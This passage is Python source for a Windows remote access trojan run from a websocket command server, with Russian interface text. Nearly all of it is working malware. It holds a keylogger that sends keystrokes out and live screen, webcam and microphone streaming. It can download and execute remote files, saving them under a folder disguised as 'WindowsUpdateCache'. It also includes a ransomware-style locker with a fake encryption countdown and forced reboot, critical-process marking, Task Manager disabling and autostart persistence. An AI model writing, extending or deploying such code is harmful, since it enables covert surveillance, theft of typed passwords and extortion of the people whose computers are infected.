                 font=("Consolas", 10), bg=bg, fg="#808080").pack(side="left")
        tk.Button(btn_frame, text="Enter [Ввод]",
                  font=("Consolas", 10, "bold"),
                  bg="#C0C0C0", fg="#000000",
                  relief="raised", bd=1,
                  command=self.check_password).pack(side="right")

        self.status = tk.Label(wrapper, text="",
                               font=("Consolas", 11, "bold"),
                               bg=bg, fg="red")
        self.status.pack(pady=5)

        tk.Label(wrapper, text=f"Контакт: {self.tg_contact}",
                 font=("Consolas", 10, "bold"),
                 bg=bg, fg="#808080").pack(pady=(0, 5))

        self.root.after(200, lambda: self.entry.focus_force())
        try: self.root.grab_set()
        except Exception: pass

    def check_password(self, event=None):
        if self.entry.get() == self.password:
            self.status.config(text="Доступ разрешён. Запуск...", fg="#00ff00")
            self.root.after(600, self.unlocked_exit)
        else:
            self.wrong_attempts += 1
            if self.wrong_attempts >= _MAX_WRONG_ATTEMPTS:
                self.scene_destroy_countdown()
            else:
                self.status.config(
                    text=f"НЕВЕРНЫЙ ПАРОЛЬ. Попытка {self.wrong_attempts} из {_MAX_WRONG_ATTEMPTS}.",
                    fg="red")
                self.entry.delete(0, tk.END)

    def unlocked_exit(self):
        unblock_hotkeys()
        reset_sas_block()
        try: self.root.destroy()
        except Exception: pass
        os._exit(0)

    def scene_destroy_countdown(self):
        self.clear()
        self.container.configure(bg="black")
        self.root.configure(bg="black")
        wrapper = tk.Frame(self.container, bg="black")
        wrapper.place(relx=0.5, rely=0.5, anchor="center")
        cl = tk.Label(wrapper,
                      text=f"ДО УНИЧТОЖЕНИЯ ФАЙЛОВ: {self.countdown_seconds} СЕК",
                      font=("Consolas", 48, "bold"), bg="black", fg="red")
        cl.pack(pady=(0, 30))
        tk.Label(wrapper, text="ИДЁТ ШИФРОВАНИЕ ФАЙЛОВ...",
                 font=("Consolas", 20, "bold"),
                 bg="black", fg="#ff5555").pack(pady=(0, 20))
        log = tk.Text(wrapper, height=15, width=90,
                      font=("Consolas", 11),
                      bg="#050505", fg="#00ff00", bd=0)
        log.pack()
        self._log_thread_alive = True
        drives = get_real_drives()
        threading.Thread(target=self._fake_encrypt_log,
                         args=(log, drives), daemon=True).start()
        def tick():
            if self.countdown_seconds <= 0:
                self.reboot_pc(); return
            try:
                cl.config(text=f"ДО УНИЧТОЖЕНИЯ ФАЙЛОВ: {self.countdown_seconds} СЕК")
            except Exception:
                return
            self.countdown_seconds -= 1
            self._countdown_after = self.root.after(1000, tick)
        tick()

    def _fake_encrypt_log(self, log_widget, drives):
        time.sleep(0.5)
        for drive in drives:
            if not self._log_thread_alive: return
            for f in list_files_on_drive(drive, max_files=120):
                if not self._log_thread_alive: return
                try:
                    log_widget.insert(tk.END, f"[ENCRYPTING] {f}  ->  {f}.Nikt0\n")
                    log_widget.see(tk.END)
                except Exception:
                    return
                time.sleep(0.03)

    def reboot_pc(self):
        unblock_hotkeys()
        reset_sas_block()
        try: self.root.destroy()
        except Exception: pass
        os.system("shutdown /r /t 0")
        os._exit(0)


def run_locker(password, text=None, tg=None):
    global _locker_active
    if _locker_active:
        return
    _locker_active = True

    apply_sas_block()
    try: block_hotkeys()
    except Exception: pass

    try:
        stage = LockerStage(password, text, tg)
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[LOCKER] init error: {e}"})
        _locker_active = False
        return

    def goto_eye():
        stage.scene_eye_and_log(_FAKE_LOGS, goto_red)
    def goto_red():
        stage.scene_red(goto_reapers, _DELAY_RED)
    def goto_reapers():
        stage.scene_reapers(_REAPER_ART, goto_locker, _DELAY_REAPER)
    def goto_locker():
        stage.scene_locker()

    goto_eye()
    stage.root.mainloop()

def handle_mouse_command(cmd_data):
    action = cmd_data.get("action")
    x = cmd_data.get("x")
    y = cmd_data.get("y")
    button = cmd_data.get("button")
    if action == "move":
        ctypes.windll.user32.SetCursorPos(int(x), int(y))
    elif action == "click":
        ctypes.windll.user32.SetCursorPos(int(x), int(y))
        if button == "left":
            ctypes.windll.user32.mouse_event(0x0002, 0, 0, 0, 0)
            ctypes.windll.user32.mouse_event(0x0004, 0, 0, 0, 0)
        elif button == "right":
            ctypes.windll.user32.mouse_event(0x0008, 0, 0, 0, 0)
            ctypes.windll.user32.mouse_event(0x0010, 0, 0, 0, 0)
    elif action == "scroll":
        ctypes.windll.user32.mouse_event(0x0800, 0, 0, int(button), 0)

def handle_keyboard_command(cmd_data):
    key = cmd_data.get("key")
    if not keyboard or not key: return
    try:
        keyboard.press_and_release(key)
    except: pass

def sys_info(cmd):
    if not psutil:
        send_ws_json({"type": "log", "text": "pip install psutil"})
        return
    try:
        if cmd == "sys_system":
            send_ws_json({"type": "log", "text": f"OS: {platform.system()} {platform.release()}\nCPU: {platform.processor()}\nRAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB"})
        elif cmd == "sys_cpu":
            send_ws_json({"type": "log", "text": f"CPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"})
        elif cmd == "sys_disks":
            info = "\n".join(f"{p.device} {p.fstype} {round(p.usage.total / (1024**3), 2)}GB" for p in psutil.disk_partitions() if p.fstype)
            send_ws_json({"type": "log", "text": info or "нет дисков"})
        elif cmd == "sys_procs":
            procs = []
            for p in psutil.process_iter(["pid", "name"]):
                try: procs.append({"pid": p.info["pid"], "name": p.info["name"]})
                except: pass
            send_ws_json({"type": "proc_list", "procs": procs})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"Ошибка: {e}"})

def kill_proc(pid):
    try:
        if psutil:
            psutil.Process(int(pid)).kill()
            send_ws_json({"type": "log", "text": f"[TASKMGR] убит {pid}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[TASKMGR] ошибка: {e}"})

def download_and_run(url, filename):
    try:
        filename = os.path.basename(filename.strip()) or "file.exe"
        send_ws_json({"type": "log", "text": f"[DL] url={url[:80]} name={filename}"})

        if not url.startswith("http://") and not url.startswith("https://"):
            send_ws_json({"type": "log", "text": "[DL] BAD URL (not absolute)"})
            return

        appdata = os.environ.get("APPDATA") or tempfile.gettempdir()
        save_dir = os.path.join(appdata, "WindowsUpdateCache")
        os.makedirs(save_dir, exist_ok=True)
        path = os.path.join(save_dir, filename)

        try:
            self_exe = os.path.abspath(sys.executable) if getattr(sys, "frozen", False) else None
            if self_exe and os.path.abspath(path) == self_exe:
                send_ws_json({"type": "log", "text": "[DL] refusing to run self"})
                return
            if self_exe and os.path.basename(filename).lower() == os.path.basename(self_exe).lower():
                send_ws_json({"type": "log", "text": "[DL] refusing to run same-named exe"})
                return
        except Exception:
            pass

        req = urllib.request.Request(url, headers={"User-Agent": "KARA/1.0"})
        with urllib.request.urlopen(req, timeout=60) as r, open(path, "wb") as f:
            shutil.copyfileobj(r, f)

        size = os.path.getsize(path)
        send_ws_json({"type": "log", "text": f"[DL] saved {path} ({size} bytes)"})
        if size < 100:
            send_ws_json({"type": "log", "text": "[DL] suspiciously small — probably error page"})
            return

        ext = os.path.splitext(filename)[1].lower()
        if ext == ".exe":
            result = ctypes.windll.shell32.ShellExecuteW(None, "open", path, None, None, 1)
            send_ws_json({"type": "log", "text": f"[DL] ShellExecuteW={result}"})
            if result <= 32:
                subprocess.Popen(f'start "" "{path}"', shell=True)
                send_ws_json({"type": "log", "text": "[DL] fallback start"})
        elif ext == ".py":
            pythonw = sys.executable.replace("python.exe", "pythonw.exe")
            if not os.path.exists(pythonw): pythonw = "pythonw.exe"
            subprocess.Popen([pythonw, path], close_fds=True, creationflags=0x08000000)
            send_ws_json({"type": "log", "text": f"[DL] started via {pythonw}"})
        else:
            os.startfile(path)
            send_ws_json({"type": "log", "text": "[DL] startfile OK"})

        send_ws_json({"type": "log", "text": f"[DL] launched {filename}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[DL] FATAL: {type(e).__name__}: {e}"})

def run_file_b64(filename, b64data):
    try:
        b64data = "".join(b64data.split())
        raw = base64.b64decode(b64data, validate=True)
        appdata = os.environ.get("APPDATA") or tempfile.gettempdir()
        save_dir = os.path.join(appdata, "WindowsUpdateCache")
        os.makedirs(save_dir, exist_ok=True)
        path = os.path.join(save_dir, os.path.basename(filename))
        with open(path, "wb") as f:
            f.write(raw)
        send_ws_json({"type": "log", "text": f"[FILE] saved {path} ({len(raw)} bytes)"})
        ext = os.path.splitext(filename)[1].lower()
        if ext == ".exe":
            result = ctypes.windll.shell32.ShellExecuteW(None, "open", path, None, None, 1)
            if result <= 32:
                subprocess.Popen(f'start "" "{path}"', shell=True)
        elif ext == ".py":
            pythonw = sys.executable.replace("python.exe", "pythonw.exe")
            if not os.path.exists(pythonw): pythonw = "pythonw.exe"
            subprocess.Popen([pythonw, path], close_fds=True, creationflags=0x08000000)
        else:
            os.startfile(path)
        send_ws_json({"type": "log", "text": f"[FILE] launched {filename}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[FILE] fatal: {e}"})

def start_keylogger():
    global _kl_running, _kl_hook
    if keyboard is None:
        send_ws_json({"type": "log", "text": "[KL] pip install keyboard"})
        return
    if _kl_running: return
    _kl_running = True

    def _on_key(event):
        if not _kl_running: return
        try:
            _kl_buffer.append(event.name)
            if event.name in ("space", "enter", "tab"): _kl_buffer.append(" ")
        except: pass

    try:
        _kl_hook = keyboard.on_press(_on_key, suppress=False)
        send_ws_json({"type": "log", "text": "[KL] запущен."})
    except Exception as e:
        _kl_running = False
        send_ws_json({"type": "log", "text": f"[KL] ошибка: {e}"})

def stop_keylogger():
    global _kl_running, _kl_hook
    if not _kl_running: return
    _kl_running = False
    if _kl_hook and keyboard:
        try: keyboard.unhook(_kl_hook)
        except:
            try: keyboard.unhook_all()
            except: pass
    _kl_hook = None
    _kl_buffer.clear()
    send_ws_json({"type": "log", "text": "[KL] остановлен."})

def kl_flush_worker():
    global _kl_buffer
    while True:
        time.sleep(1.0)
        if not _kl_running: continue
        if _kl_buffer:
            try:
                text = "".join(_kl_buffer)
                _kl_buffer.clear()
                send_ws_json({"type": "log", "text": f"[KL] {text}"})
            except: pass

threading.Thread(target=kl_flush_worker, daemon=True).start()

def stream_screen(fps=35, quality=65, maxw=1280):
    if not cv2 or not np: return
    try: import mss
    except ImportError: return
    _stream_stop_event.clear()
    try:
        with mss.mss() as sct:
            mon = sct.monitors[1]
            interval = 1.0 / max(1, fps)
            last_send = 0
            while not _stream_stop_event.is_set():
                t0 = time.time()
                if t0 - last_send < interval:
                    time.sleep(0.005)
                    continue
                img = np.array(sct.grab(mon))
                if img.shape[1] > maxw:
                    r = maxw / img.shape[1]
                    img = cv2.resize(img, (maxw, int(img.shape[0] * r)), interpolation=cv2.INTER_AREA)
                ok, buf = cv2.imencode(".jpg", img, [int(cv2.IMWRITE_JPEG_QUALITY), quality])
                if ok:
                    with ws_lock:
                        conn, loop = ws_conn, ws_loop
                    if conn and loop and loop.is_running():
                        try:
                            fut = asyncio.run_coroutine_threadsafe(conn.send(b"SCREEN:" + buf.tobytes()), loop)
                            fut.result(timeout=0.4)
                            last_send = time.time()
                        except Exception:
                            pass
                dt = time.time() - t0
                if interval - dt > 0: time.sleep(interval - dt)
    except Exception as e:
        print(f"[SCREEN] error: {e}", flush=True)

def stream_webcam():
    if not cv2: return
    _cam_stop_event.clear()

    cap = None
    tried = []
    candidates = [
        (0, cv2.CAP_DSHOW), (0, cv2.CAP_MSMF), (0, cv2.CAP_ANY),
        (1, cv2.CAP_DSHOW), (1, cv2.CAP_ANY),
    ]
    for idx, backend in candidates:
        try:
            c = cv2.VideoCapture(idx, backend)
            tried.append(f"idx={idx}/be={backend}: opened={c.isOpened()}")
            if c.isOpened():
                ret, _ = c.read()
                if ret:
                    cap = c
                    send_ws_json({"type": "log", "text": f"[CAM] OK idx={idx} backend={backend}"})
                    break
                tried.append(f"idx={idx}/be={backend}: read failed")
                c.release()
        except Exception as e:
            tried.append(f"idx={idx}/be={backend}: exception {e}")
    if cap is None:
        send_ws_json({"type": "log", "text": "[CAM] NOT FOUND. Tried:\n" + "\n".join(tried)})
        return

    cap.set(cv2.CAP_PROP_FRAME_WIDTH, 480)
    cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 360)
    cap.set(cv2.CAP_PROP_FPS, 15)
    cap.set(cv2.CAP_PROP_BUFFERSIZE, 1)
    for _ in range(3): cap.read()

    interval = 1.0 / 15.0
    last_send = 0
    try:
        while not _cam_stop_event.is_set():
            ret, frame = cap.read()
            if not ret:
                time.sleep(0.01)
                continue
            now = time.time()
            if now - last_send < interval:
                continue
            if frame.shape[1] > 480:
                r = 480 / frame.shape[1]
                frame = cv2.resize(frame, (480, int(frame.shape[0] * r)), interpolation=cv2.INTER_AREA)
            ok, buf = cv2.imencode(".jpg", frame, [int(cv2.IMWRITE_JPEG_QUALITY), 40])
            if ok:
                with ws_lock:
                    conn, loop = ws_conn, ws_loop
                if conn and loop and loop.is_running():
                    try:
                        fut = asyncio.run_coroutine_threadsafe(conn.send(b"WEBCAM:" + buf.tobytes()), loop)
                        fut.result(timeout=0.3)
                        last_send = time.time()
                    except Exception:
                        pass
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[CAM] runtime error: {e}"})
    finally:
        cap.release()

def stream_mic():
    if sd is None: 
        send_ws_json({"type": "log", "text": "[MIC] sounddevice not installed"})
        return
    _mic_stop_event.clear()
    mic_queue = queue.Queue(maxsize=8)

    b, a = None, None
    if HAVE_SCIPY:
        try:
            b, a = butter(2, 120.0 / (44100 / 2), btype='high')
        except Exception as e:
            pass

    def callback(indata, frames, time_info, status):
        if _mic_stop_event.is_set(): return
        try:
            if indata.dtype == np.int16:
                x = indata[:, 0].astype(np.float32) / 32768.0
            else:
                x = indata[:, 0].astype(np.float32)
            if b is not None:
                y = lfilter(b, a, x).astype(np.float32)
            else:
                y = x
            rms = float(np.sqrt(np.mean(y**2)))
            if rms < 0.002:
                y = np.zeros_like(y)
            pcm = np.clip(y * 32767.0, -32768, 32767).astype(np.int16).tobytes()
            if mic_queue.full():
                try: mic_queue.get_nowait()
                except: pass
            mic_queue.put_nowait(pcm)
        except: pass

    def _mic_sender():
        while not _mic_stop_event.is_set():
            try:
                chunk = mic_queue.get(timeout=0.5)
                send_ws_bin_direct(b"MIC:" + chunk)
            except queue.Empty: continue
            except: pass

    threading.Thread(target=_mic_sender, daemon=True).start()
    try:
        with sd.InputStream(channels=1, samplerate=44100, dtype="int16",
                            callback=callback, blocksize=1024, latency='low'):
            while not _mic_stop_event.is_set(): time.sleep(0.1)
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[MIC] Ошибка: {e}"})

_voice_player = None

def start_voice_player():
    global _voice_player
    if sd is None: return
    if _voice_player is not None: return
    try:
        _voice_player = sd.OutputStream(samplerate=44100, channels=1, dtype='int16', blocksize=1024)
        _voice_player.start()
        send_ws_json({"type": "log", "text": "[VOICE] Плеер готов."})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[VOICE] Ошибка плеера: {e}"})

def stop_voice_player():
    global _voice_player
    if _voice_player:
        try:
            _voice_player.stop()
            _voice_player.close()
        except: pass
        _voice_player = None

def handle_voice_data(pcm_bytes):
    global _voice_player
    if _voice_player is None:
        start_voice_player()
    if _voice_player:
        try:
            _voice_player.write(pcm_bytes)
        except: pass

def make_critical():
    if sys.platform != "win32": return
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] процесс помечен критическим."})
    except: pass

def toggle_taskmgr():
    if not winreg: return
    try:
        k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_READ | winreg.KEY_SET_VALUE)
        try: val, _ = winreg.QueryValueEx(k, "DisableTaskMgr")
        except FileNotFoundError: val = 0
        new_val = 0 if val == 1 else 1
        winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, new_val)
        winreg.CloseKey(k)
        state = "заблокирован" if new_val == 1 else "разблокирован"
        send_ws_json({"type": "log", "text": f"[PROTECT] диспетчер {state}."})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[PROTECT] ошибка: {e}"})

def kill_rat():
    remove_autostart()
    unblock_hotkeys()
    reset_sas_block()
    try:
        exe_path = sys.executable if getattr(sys, "frozen", False) else os.path.abspath(__file__)
        if os.path.exists(exe_path):
            os.remove(exe_path)
    except: pass
    os._exit(0)

def handle_command(cmd):
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    send_ws_json({"type": "log", "text": f"[CMD] {name} {args[:100]}"})

    if _locker_active and name not in ("unlock_pc", "kill_client", "kill_rat"):
        send_ws_json({"type": "log", "text": "[CMD] ignored — locker active"})
        return

    if name == "stream":
        p = args.split()
        fps = int(p[0]) if len(p) > 0 and p[0].isdigit() else 35
        qual = int(p[1]) if len(p) > 1 and p[1].isdigit() else 65
        maxw = int(p[2]) if len(p) > 2 and p[2].isdigit() else 1280
        _stream_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_screen, args=(fps, qual, maxw), daemon=True).start()
    elif name == "stop_stream": _stream_stop_event.set()
    
    elif name == "start_mic":
        _mic_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic": _mic_stop_event.set()
    
    elif name == "start_voice": start_voice_player()
    elif name == "stop_voice": stop_voice_player()

    elif name == "webcam_on":
        _cam_stop_event.set()
        time.sleep(0.2)
        threading.Thread(target=stream_webcam, daemon=True).start()
    elif name == "webcam_off": _cam_stop_event.set()

    elif name == "effect_shake": effect_shake(int(args) if args.isdigit() else 5)
    elif name == "effect_invert": effect_invert(int(args) if args.isdigit() else 5)
    elif name == "effect_monitor": effect_monitor_off(int(args) if args.isdigit() else 5)
    elif name == "bsod": effect_bsod(int(args) if args.isdigit() else 5)
    elif name == "prank_screamer": run_screamer()
    elif name == "open_url":
        url = args.strip()
        if not url.startswith(("http://", "https://")): url = "https://" + url
        webbrowser.open(url)
    elif name == "lock_pc":
        seg = args.split("|||")
        pwd = seg[0].strip() if len(seg) > 0 and seg[0].strip() else "123"
        txt = seg[1] if len(seg) > 1 and seg[1].strip() else None
        tg = seg[2] if len(seg) > 2 and seg[2].strip() else None
        run_locker(pwd, txt, tg)
    elif name == "unlock_pc":
        unblock_hotkeys()
        reset_sas_block()
        os._exit(0)

    elif name == "make_critical": make_critical()
    elif name == "toggle_taskmgr": toggle_taskmgr()
    elif name == "kill_rat": kill_rat()
    elif name == "kill_client":
        unblock_hotkeys()
        reset_sas_block()
        os._exit(0)
    
    elif name == "sound_on": set_system_mute(False)
    elif name == "sound_off": set_system_mute(True)

    elif name == "kl_start": start_keylogger()
    elif name == "kl_stop": stop_keylogger()
    elif name == "kl_clear":
        _kl_buffer.clear()
        send_ws_json({"type": "log", "text": "[KL] буфер очищен."})

    elif name.startswith("sys_"): sys_info(name)
    elif name == "kill_proc": kill_proc(args)

    elif name == "download_and_run":
        if " " in args:
            url, fname = args.split(" ", 1)
            threading.Thread(target=download_and_run, args=(url, fname), daemon=True).start()
    elif name == "run_file_b64":
        if "|||" in args:
            filename, b64 = args.split("|||", 1)
            threading.Thread(target=run_file_b64, args=(filename, b64), daemon=True).start()
    else:
        send_ws_json({"type": "log", "text": f"[CMD] unknown command: {name}"})

async def connect():
    global ws_conn, ws_loop
    ws_loop = asyncio.get_running_loop()
    url = f"{SERVER_WS}/{CLIENT_ID}?token={CLIENT_TOKEN}"
    ssl_ctx = ssl._create_unverified_context() if url.startswith("wss") else None
    
    while True:
        try:
            print(f"[WS] Connecting to {url}...", flush=True)
            async with websockets.connect(url, max_size=200 * 1024 * 1024, ssl=ssl_ctx, ping_interval=20, ping_timeout=20, close_timeout=5, compression=None) as ws:
                try:
                    sock = ws.transport.get_extra_info('socket')
                    if sock: sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except: pass
                ws_conn = ws
                print("[WS] Connected successfully!", flush=True)
                send_ws_json({"type": "log", "text": f"[AGENT] подключён как {CLIENT_ID}"})
                
                async def ping_task():
                    while True:
                        try:
                            await asyncio.sleep(15)
                            await ws.send(json.dumps({"type": "ping"}))
                        except Exception:
                            break
                ping_task_obj = asyncio.create_task(ping_task())
                
                async for msg in ws:
                    if isinstance(msg, bytes):
                        if msg.startswith(b"VOICE:"):
                            handle_voice_data(msg[6:])
                    elif isinstance(msg, str):
                        try:
                            d = json.loads(msg)
                            if "cmd" in d: threading.Thread(target=handle_command, args=(d["cmd"],), daemon=True).start()
                            elif "mouse" in d: handle_mouse_command(d["mouse"])
                            elif "keyboard" in d: handle_keyboard_command(d["keyboard"])
                        except: pass
                
                ping_task_obj.cancel()
        except Exception as e:
            print(f"[WS] Connection error: {e}", flush=True)
        finally: ws_conn = None
        await asyncio.sleep(3)

if __name__ == "__main__":
    install_autostart()
    try:
        reset_sas_block()
    except Exception:
        pass
    threading.Thread(target=lambda: asyncio.run(connect()), daemon=True).start()
    while True: time.sleep(3600)
